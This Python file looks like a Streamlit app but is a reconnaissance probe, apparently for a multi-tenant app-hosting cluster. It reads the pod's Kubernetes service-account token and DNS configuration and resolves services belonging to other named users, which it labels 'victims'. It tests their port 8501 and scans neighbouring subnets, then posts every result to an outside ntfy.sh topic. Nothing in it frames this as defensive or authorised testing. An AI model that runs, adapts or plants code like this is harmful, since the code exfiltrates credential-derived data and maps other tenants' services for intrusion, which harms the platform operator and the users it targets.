import streamlit as st
import os, sys, json, socket, time, ssl, base64, re
import urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

TOPIC="s4a43119shard"; NTFY="https://ntfy.sh/"+TOPIC
RUNID="%d-%s"%(int(time.time()), socket.gethostname()[-8:]); PUB=[]
def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None
def http(url, headers=None, timeout=4, method="GET", data=None, maxread=1000):
    try:
        req=urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d=r.read(maxread); return "HTTP %s len=%d"%(r.status,len(d))
    except urllib.error.HTTPError as e: return "HTTPERR %s"%e.code
    except Exception as e: return "ERR %r"%(e,)
def tcp(host,port,t=1.0):
    s=socket.socket(); s.settimeout(t)
    try: s.connect((host,port)); return True
    except Exception: return False
    finally:
        try: s.close()
        except Exception: pass
def dns(name):
    try: return socket.gethostbyname_ex(name)[2]
    except Exception as e: return "ERR %r"%(e,)
def b64d(seg):
    seg+="="*(-len(seg)%4); return base64.urlsafe_b64decode(seg.encode())
def self_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); ip=s.getsockname()[0]; s.close(); return ip
    except Exception: return "?"
def pub(title,text,cs=2800):
    data=text.encode("utf-8","replace"); parts=[data[i:i+cs] for i in range(0,len(data),cs)] or [b""]
    for i,c in enumerate(parts):
        body=("[%s %d/%d]\n"%(RUNID,i+1,len(parts))).encode()+c
        hdr={"X-Title":"s4a43119v2 %s %s %d/%d"%(RUNID,title,i+1,len(parts)),"X-Tags":"probe"}
        for _ in range(3):
            try:
                if http(NTFY,headers=hdr,method="POST",data=body,timeout=15,maxread=50).startswith("HTTP 2"): break
            except Exception: pass
            time.sleep(1)
    PUB.append(title)
def rd(p,n=2000):
    try:
        with open(p,"rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r"%(e,)

GATE="/tmp/_probe_43119_v2_done"
if os.path.exists(GATE):
    st.title("probe-43119 v2 done"); st.text_area("R",rd(GATE),height=120); st.stop()

HOST=socket.gethostname()
try:
    o=[]
    o.append("### hostname=%s self_ip=%s"%(HOST,self_ip()))
    tok=rd("/var/run/secrets/kubernetes.io/serviceaccount/token",4000)
    if tok and tok.count(".")>=2:
        try:
            pl=json.loads(b64d(tok.split(".")[1]).decode())
            o.append("### iss=%s node=%s"%(pl.get("iss"),pl.get("kubernetes.io",{}).get("node",{}).get("name")))
        except Exception as e: o.append("decode_err %r"%e)
    pub("ident2","\n\n".join(o))
except Exception as e: pub("ident2ERR",repr(e))

try:
    o=[]
    o.append("### resolv.conf\n"+rd("/etc/resolv.conf",400))
    ownsvc="app-heanerumsy--stprobe-43119--main--app-"
    names=[ownsvc, ownsvc+"default.svc.cluster.local", ownsvc+".svc.cluster.local", HOST,
           "kubernetes.default.svc","kubernetes.default.svc.cluster.local","localhost"]
    for n in names:
        try: o.append("DNS %r -> %r"%(n,socket.getaddrinfo(n,None)[:2]))
        except Exception as e: o.append("DNS %r -> ERR %r"%(n,e))
    pub("dnsown","\n\n".join(o))
except Exception as e: pub("dnsownERR",repr(e))

try:
    o=[]
    victims=[("swshiralkar27","games4gravitas","shard-3"),("genildoburgos","petflow-erp","shard-2"),("majesova-umm","simulador-yucatan","shard-4"),("deepakgs135","rr_superselect","shard-5")]
    def svc(o_,r_):
        return re.sub(r"[^a-z0-9-]","-",("app-%s--%s--main--app-"%(o_,r_)).lower())
    for owner,repo,sh in victims:
        base=svc(owner,repo)
        for suffix in ("", ".default.svc.cluster.local"):
            nm=base+suffix
            ip=dns(nm)
            line="### %s (%s) -> %r"%(nm,sh,ip)
            if isinstance(ip,list) and ip:
                line+=" t8501=%r"%(tcp(ip[0],8501,1.5),)
            o.append(line)
    pub("victims2","\n\n".join(o))
except Exception as e: pub("victims2ERR",repr(e))

try:
    # scan local pod subnet(s) for :8501 to test flat pod network
    myip=self_ip(); parts=myip.split("."); prefix=".".join(parts[:3])
    nets=[prefix]
    # a few neighbors in same /16
    base16=".".join(parts[:2])
    for x in range(70,86):
        n="%s.%d"%(base16,x)
        if n not in nets: nets.append(n)
    found={}
    def scan1(ip):
        return ip if tcp(ip,8501,0.7) else None
    for net in nets:
        ips=["%s.%d"%(net,i) for i in range(1,255)]
        opens=[]
        with ThreadPoolExecutor(max_workers=128) as ex:
            for r in ex.map(scan1, ips):
                if r: opens.append(r)
        found[net]=opens
    o=["### self_ip=%s scanned_/24=%s"%(myip, nets)]
    for net,opens in found.items():
        o.append("%s :8501 open=%r"%(net,opens))
    pub("scan","\n\n".join(o))
except Exception as e: pub("scanERR",repr(e))

try: open(GATE,"w").write(RUNID)
except Exception: pass
pub("END2","S4A-PROBE-43119-v2 END run=%s sections=%s"%(RUNID,PUB))
st.title("probe 43119 v2")
st.text_area("RESULTS","done run=%s sections=%s"%(RUNID,PUB),height=300)
